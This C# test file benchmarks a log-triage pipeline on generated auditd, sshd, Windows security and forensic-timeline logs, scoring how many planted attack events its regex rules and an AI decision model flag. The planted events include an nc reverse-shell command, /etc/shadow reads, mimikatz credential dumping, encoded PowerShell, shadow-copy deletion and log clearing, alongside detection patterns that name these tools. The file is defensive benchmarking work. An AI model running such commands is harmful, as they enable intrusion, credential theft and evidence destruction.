// SPDX-License-Identifier: AGPL-3.0-only OR LicenseRef-Farzan-Commercial
// Copyright (C) 2026 Binchitects
using System.Globalization;
using System.Text;
using System.Text.Json.Nodes;
using Llm.Api.Chat.Tools;
using Llm.Core.Data;
using Llm.Core.Pipelines;
using Microsoft.AspNetCore.Mvc.Testing;
using Microsoft.EntityFrameworkCore;
using Microsoft.Extensions.DependencyInjection;
using Xunit.Abstractions;

namespace Llm.Tests;

public sealed class PipelineBenchFactAttribute : FactAttribute
{
    public PipelineBenchFactAttribute()
    {
        if (Environment.GetEnvironmentVariable("PIPELINE_BENCH") is null || Environment.GetEnvironmentVariable("LAYA_URL") is null)
        {
            Skip = "The pipelines' benchmark: set PIPELINE_BENCH to the events a log (e.g. 20000) and LAYA_URL to a running laya.";
        }
    }
}

/// <summary>
/// Generated audit, sign-in, Windows security and forensic timeline logs, with attacks planted in them, through a pipeline
/// with the real decision model: how fast, and how many of the planted events are flagged. Nothing in them is real.
/// </summary>
[Collection(nameof(AppCollection))]
public sealed class PipelineBenchmarkTests(AppFixture app, ITestOutputHelper output)
{
    private static readonly DateTimeOffset Start = new(2026, 3, 1, 0, 0, 0, TimeSpan.Zero);
    private static readonly string[] Users = ["ann", "bob", "carol", "dave", "erin", "frank", "grace", "heidi", "ivan", "judy", "deploy", "backup"];

    private sealed record Line(string Text, bool Bad);

    /// <summary>One event a second, so an event's time says which line it was.</summary>
    private static List<Line> Generate(int count, Func<Random, DateTimeOffset, string> routine, Func<Random, DateTimeOffset, string>[] attacks)
    {
        var random = new Random(20261220);
        return [.. Enumerable.Range(0, count).Select(i => i % 200 == 137
            ? new Line(attacks[i / 200 % attacks.Length](random, Start.AddSeconds(i)), true)
            : new Line(routine(random, Start.AddSeconds(i)), false))];
    }

    private static string Pick(Random r, params string[] from) => from[r.Next(from.Length)];

    private static string User(Random r) => Users[r.Next(Users.Length)];

    private static (string Name, string Type, string Header, string[] Rules, List<Line> Lines)[] Logs(int count)
    {
        static string Audit(Random r, DateTimeOffset at, string type, string rest) => $"type={type} msg=audit({at.ToUnixTimeSeconds()}.{r.Next(1000):000}:{r.Next(1, 999999)}): pid={r.Next(100, 60000)} uid=0 {rest}";
        static string Sys(DateTimeOffset at, Random r, string rest) => $"{at.ToString("MMM d HH:mm:ss", CultureInfo.InvariantCulture)} web{r.Next(1, 9)} {rest}";
        static string Win(DateTimeOffset at, Random r, int id, string user, string message) =>
            new JsonObject { ["time"] = at.ToString("O"), ["host"] = $"WS{r.Next(1, 20):00}", ["user"] = user, ["EventID"] = id, ["message"] = message }.ToJsonString();
        static string Fs(DateTimeOffset at, Random r, string user, string message) => $"{at:O},ws{r.Next(1, 9)},{user},\"{message.Replace("\"", "\"\"", StringComparison.Ordinal)}\"";

        return
        [
            ("auditd", "text/plain", "", ["/etc/shadow", @"useradd|usermod\b.*-G (sudo|wheel)", @"\bnc\b.*-e |/dev/tcp/", @"auditctl\b.*-D\b"], Generate(count,
                (r, at) => r.Next(3) switch
                {
                    0 => Audit(r, at, "USER_AUTH", $"acct=\"{User(r)}\" exe=\"/usr/sbin/sshd\" res=success"),
                    1 => Audit(r, at, "EXECVE", $"a0=\"{Pick(r, "ls", "cat", "grep", "systemctl", "tail", "df")}\" a1=\"{Pick(r, "-la", "/var/log/app.log", "status", "-h")}\""),
                    _ => Audit(r, at, "CRED_ACQ", $"acct=\"{User(r)}\" exe=\"/usr/sbin/cron\" res=success"),
                },
                [
                    (r, at) => Audit(r, at, "EXECVE", "a0=\"cat\" a1=\"/etc/shadow\""),
                    (r, at) => Audit(r, at, "EXECVE", $"a0=\"usermod\" a1=\"-G sudo {User(r)}\""),
                    (r, at) => Audit(r, at, "EXECVE", "a0=\"nc\" a1=\"-e /bin/sh 203.0.113.9 4444\""),
                    (r, at) => Audit(r, at, "EXECVE", "a0=\"auditctl\" a1=\"-D\""),
                ])),
            ("sshd", "text/plain", "", ["Accepted .* for root", "Failed password for invalid user", "session opened for user root by \\(uid=[1-9]", "authorized_keys"], Generate(count,
                (r, at) => r.Next(3) switch
                {
                    0 => Sys(at, r, $"sshd[{r.Next(100, 9999)}]: Accepted publickey for {User(r)} from 10.0.{r.Next(5)}.{r.Next(1, 250)} port {r.Next(1024, 60000)} ssh2"),
                    1 => Sys(at, r, $"sshd[{r.Next(100, 9999)}]: pam_unix(sshd:session): session closed for user {User(r)}"),
                    _ => Sys(at, r, $"CRON[{r.Next(100, 9999)}]: pam_unix(cron:session): session opened for user {User(r)} by (uid=0)"),
                },
                [
                    (r, at) => Sys(at, r, $"sshd[{r.Next(100, 9999)}]: Accepted password for root from 203.0.113.{r.Next(1, 250)} port 4022 ssh2"),
                    (r, at) => Sys(at, r, $"sshd[{r.Next(100, 9999)}]: Failed password for invalid user admin from 198.51.100.{r.Next(1, 250)} port 52011 ssh2"),
                    (r, at) => Sys(at, r, "sudo: session opened for user root by (uid=1001)"),
                    (r, at) => Sys(at, r, $"sudo: {User(r)} : COMMAND=/usr/bin/tee -a /root/.ssh/authorized_keys"),
                ])),
            ("windows security", "text/plain", "", ["audit log was cleared", "-enc(odedcommand)? ", "added to the Administrators", "mimikatz|sekurlsa"], Generate(count,
                (r, at) => r.Next(3) switch
                {
                    0 => Win(at, r, 4624, User(r), "An account was successfully logged on. Logon type 3"),
                    1 => Win(at, r, 4688, User(r), $"A new process has been created: C:\\Program Files\\{Pick(r, "Teams\\teams.exe", "Office\\winword.exe", "Git\\git.exe", "Edge\\msedge.exe")}"),
                    _ => Win(at, r, 4634, User(r), "An account was logged off"),
                },
                [
                    (r, at) => Win(at, r, 1102, User(r), "The audit log was cleared"),
                    (r, at) => Win(at, r, 4688, User(r), "A new process has been created: powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AA=="),
                    (r, at) => Win(at, r, 4732, User(r), "A member was added to the Administrators group: svc_update"),
                    (r, at) => Win(at, r, 4688, User(r), "A new process has been created: C:\\Temp\\m.exe sekurlsa::logonpasswords"),
                ])),
            ("forensic timeline", "text/csv", "time,host,user,message\n", ["vssadmin delete shadows", @"\\Temp\\.*\.(exe|ps1) created", "Run key .* added", "timestomp"], Generate(count,
                (r, at) => Fs(at, r, User(r), r.Next(3) switch
                {
                    0 => $"File modified C:\\Users\\{User(r)}\\Documents\\report{r.Next(500)}.docx",
                    1 => $"File accessed C:\\Windows\\System32\\{Pick(r, "kernel32.dll", "ntdll.dll", "user32.dll", "shell32.dll")}",
                    _ => $"Prefetch updated {Pick(r, "OUTLOOK.EXE", "CHROME.EXE", "EXCEL.EXE", "EXPLORER.EXE")}-{r.Next(0x1000, 0xffff):X}.pf",
                }),
                [
                    (r, at) => Fs(at, r, User(r), "Process started vssadmin delete shadows /all /quiet"),
                    (r, at) => Fs(at, r, User(r), $"File C:\\Windows\\Temp\\svc{r.Next(99)}.exe created"),
                    (r, at) => Fs(at, r, User(r), "Registry Run key HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\updater added"),
                    (r, at) => Fs(at, r, User(r), "File C:\\Windows\\System32\\evil.dll timestomp: created time set before the disk was formatted"),
                ])),
        ];
    }

    private async Task<(TimeSpan Queued, TimeSpan Read)> FeedAsync(TestBrowser admin, Guid id, string text, string type)
    {
        var watch = System.Diagnostics.Stopwatch.StartNew();
        var path = $"/api/admin/pipelines/{id}/upload{(type == "text/csv" ? "?format=csv" : "")}";
        await StatusAssert.Is(System.Net.HttpStatusCode.OK, await admin.Http.PostAsync(new Uri(path, UriKind.Relative), new StringContent(text, Encoding.UTF8, type)));
        var queued = watch.Elapsed;
        var next = TimeSpan.FromSeconds(30);
        while (true)
        {
            var left = (await admin.JsonAsync(await admin.GetAsync($"/api/admin/pipelines/{id}"))).GetProperty("queued").GetInt64();
            if (left == 0)
            {
                return (queued, watch.Elapsed);
            }
            if (watch.Elapsed > next)
            {
                output.WriteLine($"  … {left} waiting after {watch.Elapsed.TotalSeconds:0} s");
                next += TimeSpan.FromSeconds(30);
            }
            Assert.True(watch.Elapsed < TimeSpan.FromMinutes(20), "Not read in twenty minutes.");
            await Task.Delay(200);
        }
    }

    /// <summary>The share of planted events kept as flagged (and as flagged or unsure), and of the flagged that were planted.</summary>
    private static async Task<string> FoundAsync(WebApplicationFactory<Program> f, Guid id, List<Line> lines)
    {
        await using var scope = f.Services.CreateAsyncScope();
        var db = scope.ServiceProvider.GetRequiredService<AppDbContext>();
        var kept = await db.PipelineEvents.AsNoTracking().Where(e => e.PipelineId == id).Select(e => new { e.At, e.Status }).ToListAsync();
        bool Bad(DateTimeOffset at) => lines[(int)Math.Round((at - Start).TotalSeconds)].Bad;
        var planted = lines.Count(l => l.Bad);
        var flagged = kept.Where(e => e.Status == PipelineEvent.Flagged).ToList();
        var hit = flagged.Count(e => Bad(e.At));
        var seen = kept.Count(e => e.Status is PipelineEvent.Flagged or PipelineEvent.Unsure && Bad(e.At));
        var unsure = kept.Count(e => e.Status == PipelineEvent.Unsure);
        return $"planted {planted}: flagged {hit} ({100.0 * hit / planted:0}%), flagged or unsure {seen} ({100.0 * seen / planted:0}%); "
            + $"flagged in all {flagged.Count} ({(flagged.Count == 0 ? 0 : 100.0 * hit / flagged.Count):0}% planted); unsure in all {unsure}";
    }

    [PipelineBenchFact]
    public async Task Audit_and_forensic_logs_through_a_pipeline()
    {
        var count = int.Parse(Environment.GetEnvironmentVariable("PIPELINE_BENCH")!, CultureInfo.InvariantCulture);
        var url = Environment.GetEnvironmentVariable("LAYA_URL")!;
        using var f = app.Create(app.ConnectionStringFor("pipebench_" + Guid.NewGuid().ToString("N")[..8]), new FakeGateway(),
            new Dictionary<string, string?> { ["Auth:DataKey"] = "a-data-key-for-pipeline-bench", ["Modules:laya"] = "true", ["Laya:Url"] = url });
        var admin = await new TestBrowser(f).SignedInAsync("admin", AppFixture.AdminPassword);
        var question = new
        {
            suspicious = new { type = "noul", instructions = "Is this log line a sign of an intrusion, an attacker or tampering with evidence?" },
        };

        async Task<Guid> MakeAsync(string name, object spec) =>
            (await admin.JsonAsync(await admin.PostAsync("/api/admin/pipelines", new { name, spec }))).GetProperty("id").GetGuid();

        foreach (var (name, type, header, patterns, lines) in Logs(count).Where(l => l.Name.StartsWith(Environment.GetEnvironmentVariable("PIPELINE_BENCH_LOG") ?? "", StringComparison.Ordinal)))
        {
            var text = header + string.Join('\n', lines.Select(l => l.Text)) + "\n";
            var rules = patterns.Select((p, i) => new { name = $"rule {i + 1}", pattern = p }).ToArray();
            output.WriteLine($"== {name}: {lines.Count} events, {Encoding.UTF8.GetByteCount(text) / 1024} KiB");
            foreach (var (mode, spec) in new (string, object)[]
            {
                ("rules", new { rules, sample = 0 }),
                ("model", new { questions = question, flagWhen = new { suspicious = new[] { "yes" } }, sample = 0 }),
            })
            {
                var id = await MakeAsync($"{name} {mode}", spec);
                var (queued, read) = await FeedAsync(admin, id, text, type);
                output.WriteLine($"  {mode}: queued in {queued.TotalSeconds:0.00} s ({lines.Count / queued.TotalSeconds:0}/s), all decided in {read.TotalSeconds:0.0} s ({lines.Count / read.TotalSeconds:0}/s)");
                output.WriteLine($"  {mode}: {await FoundAsync(f, id, lines)}");
                if (mode == "model")
                {
                    // Again, with what was learnt: the same shapes are now in the cache.
                    var again = await FeedAsync(admin, id, text, type);
                    output.WriteLine($"  model, second pass: all decided in {again.Read.TotalSeconds:0.0} s ({lines.Count / again.Read.TotalSeconds:0}/s)");
                }
            }
        }

        var laya = f.Services.GetRequiredService<LayaClient>();
        var (_, stats) = await laya.ForwardAsync(HttpMethod.Get, "/v1/triage/stats", null, CancellationToken.None);
        foreach (var w in JsonNode.Parse(stats)!["workflows"]!.AsArray())
        {
            output.WriteLine("triage " + w!.ToJsonString());
        }
    }
}
